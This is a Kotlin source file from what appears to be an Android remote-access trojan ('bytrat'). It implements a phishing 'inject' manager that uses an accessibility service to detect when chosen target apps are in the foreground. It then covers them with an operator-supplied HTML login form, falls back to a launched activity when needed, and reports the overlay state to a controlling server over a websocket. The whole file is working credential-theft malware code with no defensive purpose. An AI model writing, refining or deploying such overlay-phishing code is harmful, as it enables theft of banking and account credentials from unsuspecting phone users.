package com.bytrat.core.bg

import android.content.Context
import android.content.Intent
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import com.bytrat.core.App
import java.lang.ref.WeakReference

/**
 * Manages the inject on top of the target application.
 * Prefers an accessibility overlay (TYPE_ACCESSIBILITY_OVERLAY, no
 * SYSTEM_ALERT_WINDOW and no background-activity restriction); PhishActivity is
 * the fallback when the accessibility service is gone.
 */
object PhishOverlayManager {

    @Volatile var targetPkgs: Set<String> = emptySet()
    @Volatile var html: String = ""
    @Volatile var mode: String = "manual"   // once | always | manual
    @Volatile var isActive: Boolean = false

    private val TRANSIENT_PKGS = setOf(
        "android",
        "com.android.systemui",
        "com.android.permissioncontroller",
        "com.google.android.permissioncontroller",
        "com.android.packageinstaller",
        "com.android.vpndialogs",
        "com.google.android.inputmethod.latin",
        "com.touchtype.swiftkey",
        "com.samsung.android.honeyboard",
        "ru.yandex.androidkeyboard",
        "com.baidu.input",
    )

    @Volatile private var overlayVisible: Boolean = false
    @Volatile private var overlayPkg: String = ""
    // `once` means "submitted", not "closed": only a bridge submit consumes it.
    private val onceGate = OnceGate()
    @Volatile private var hostSubmitted = false

    private val mainHandler = Handler(Looper.getMainLooper())
    private var currentHost: WeakReference<PhishHost>? = null
    // A non-target foreground is only trusted after it stays for a moment;
    // this avoids closing the inject on a transient launcher/system event.
    private var hideRunnable: Runnable? = null
    @Volatile private var lastForegroundPkg: String = ""
    // After the user closes/submits an inject, the target window regains focus
    // and would re-open it immediately. Ignore that same package for a moment.
    @Volatile private var lastDonePkg: String = ""
    private var lastDoneAt = 0L

    private const val DISMISS_GRACE_MS = 1_500L

    // ─── public API ───────────────────────────────────────────────────────────

    fun start(context: Context, pkgs: Set<String>, htmlContent: String, overlayMode: String) {
        // Serialize with stop()/foreground callbacks on the main thread.
        mainHandler.post {
            hideRunnable?.let { mainHandler.removeCallbacks(it) }
            hideRunnable = null
            // A repeated foreground event (or a re-kick with the same bundle)
            // must not reload an open form and wipe what the user typed.
            if (overlayVisible && overlayPkg in pkgs && html == htmlContent) {
                targetPkgs = pkgs
                mode = overlayMode
                isActive = true
                reportState(context)
                probeForeground(context)
                return@post
            }
            // A previous inject may still be on screen: finish it before swapping.
            currentHost?.get()?.close()
            currentHost = null
            overlayVisible = false
            overlayPkg = ""
            targetPkgs = pkgs
            html = htmlContent
            mode = overlayMode
            isActive = true
            // An explicit start wins over the dismiss grace and previous marks.
            lastDonePkg = ""
            lastDoneAt = 0L
            onceGate.reset()
            hostSubmitted = false
            reportState(context)
            // The operator may start an inject while the target is already in
            // the foreground, so no new window event will arrive. Probe once.
            probeForeground(context)
        }
    }

    fun stop(context: Context) {
        mainHandler.post {
            hideRunnable?.let { mainHandler.removeCallbacks(it) }
            hideRunnable = null
            isActive = false
            currentHost?.get()?.close()
            currentHost = null
            overlayVisible = false
            overlayPkg = ""
            reportState(context)
        }
    }

    private fun probeForeground(context: Context) {
        if (!isActive) return
        val fg = try {
            UiAssistBridge.getService()?.rootInActiveWindow?.packageName?.toString()
        } catch (_: Exception) {
            null
        }
        if (!fg.isNullOrBlank()) onForeground(context, fg)
    }

    /** Called from UiAssistBridge every time the foreground package changes. */
    fun onForeground(context: Context, pkg: String) {
        if (!isActive) return
        // Our own package (PhishActivity, KeepAliveActivity, StealthReadActivity...) -
        // we ignore: this is not a change of the target application, but our own screens.
        if (pkg == context.packageName) return
        // System dialogs, keyboard and other transit windows do not change the target application.
        if (pkg in TRANSIENT_PKGS) return
        lastForegroundPkg = pkg  // Fix 1: track current foreground for race check in showActivity
        com.bytrat.core.diag.DiagLog.onOverlay(pkg, overlayVisible, pkg in targetPkgs)
        if (pkg in targetPkgs) {
            hideRunnable?.let { mainHandler.removeCallbacks(it) }
            if (mode == "once" && !onceGate.canShow(pkg)) return
            if (overlayVisible && overlayPkg == pkg) return  // already shown
            if (overlayVisible) {
                // Switching targets: close the previous host (activity or
                // window) instead of stacking the new one over it.
                currentHost?.get()?.close()
                currentHost = null
                overlayVisible = false
                overlayPkg = ""
            }
            val coolingDown = pkg == lastDonePkg &&
                SystemClock.uptimeMillis() - lastDoneAt < DISMISS_GRACE_MS
            if (!coolingDown) showActivity(context, pkg)
        } else if (overlayVisible) {
            android.util.Log.d("PhishOverlay", "foreign foreground pkg=$pkg overlay=$overlayPkg")
            hideRunnable?.let { mainHandler.removeCallbacks(it) }
            val hide = Runnable {
                android.util.Log.d("PhishOverlay", "hide pkg=$pkg last=$lastForegroundPkg overlay=$overlayPkg")
                if (lastForegroundPkg == pkg && overlayVisible && overlayPkg != pkg) {
                    currentHost?.get()?.close()
                    currentHost = null
                }
            }
            hideRunnable = hide
            mainHandler.postDelayed(hide, 500)
        }
    }

    // ─── lifecycle callbacks from the overlay host ───────────────────────────

    fun onHostShown(host: PhishHost, pkg: String) {
        hideRunnable?.let { mainHandler.removeCallbacks(it) }
        // A directly launched fallback activity must not stack over another
        // host that is still attached.
        val previous = currentHost?.get()
        if (previous != null && previous !== host) {
            try { previous.close() } catch (_: Throwable) {}
        }
        currentHost = WeakReference(host)
        overlayVisible = true
        overlayPkg = pkg
        hostSubmitted = false
        // Do NOT mark shown yet — only a submit consumes the `once` shot.
        reportState(host.context)
    }

    /** The bridge delivered a form; `once` may now consume this package. */
    fun onHostSubmitted(host: PhishHost, pkg: String) {
        if (currentHost?.get() !== host) return
        if (pkg != overlayPkg) return
        hostSubmitted = true
    }

    fun onHostDone(host: PhishHost, context: Context, pkg: String) {
        // A finishing old host must not clear the state of a newer overlay.
        if (currentHost?.get() !== host) return
        overlayVisible = false
        overlayPkg = ""
        currentHost = null
        lastDonePkg = pkg
        lastDoneAt = SystemClock.uptimeMillis()
        // Only an actual submit consumes a `once` package; ✕/BACK keeps it armed.
        if (hostSubmitted) onceGate.markCompleted(pkg)
        hostSubmitted = false
        if (mode == "once" && targetPkgs.isNotEmpty() &&
            targetPkgs.all { !onceGate.canShow(it) }) isActive = false
        reportState(context)
    }

    fun onHostDestroyed(host: PhishHost) {
        if (currentHost?.get() !== host) return
        if (overlayVisible) {
            overlayVisible = false
            overlayPkg = ""
        }
        currentHost = null
        reportState(host.context)
    }

    /**
     * The accessibility service is going away: its TYPE_ACCESSIBILITY_OVERLAY
     * window disappears with it, so drop the stale "shown" state. A fallback
     * activity is independent and stays tracked.
     */
    fun onServiceLost() {
        val host = currentHost?.get()
        if (host is PhishOverlayWindow) {
            currentHost = null
            overlayVisible = false
            overlayPkg = ""
            try { host.close() } catch (_: Throwable) {}
            reportState(host.context)
        } else if (host == null && overlayVisible) {
            // The weak host vanished with the service.
            overlayVisible = false
            overlayPkg = ""
        }
    }

    // ─── private ──────────────────────────────────────────────────────────────

    private fun showActivity(context: Context, pkg: String) {
        mainHandler.post {
            // Fix 1: re-check that the target package is still in foreground before launching
            if (!isActive || lastForegroundPkg != pkg) return@post
            val service = UiAssistBridge.getService()
            if (service != null && PhishOverlayWindow.show(service, pkg, html)) return@post
            val intent = Intent(context, PhishActivity::class.java).apply {
                putExtra(PhishActivity.EXTRA_PKG, pkg)
                addFlags(
                    Intent.FLAG_ACTIVITY_NEW_TASK or
                    Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
                )
            }
            try { context.startActivity(intent) } catch (_: Exception) {}
        }
    }

    private fun reportState(context: Context) {
        val ws = (context.applicationContext as? App)?.wsClient ?: return
        ws.sendRaw(
            "{\"type\":\"event\",\"event\":\"phish_state\"," +
            "\"active\":$isActive,\"shown\":$overlayVisible," +
            "\"pkg\":\"${overlayPkg.esc()}\"}"
        )
    }

    private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
}
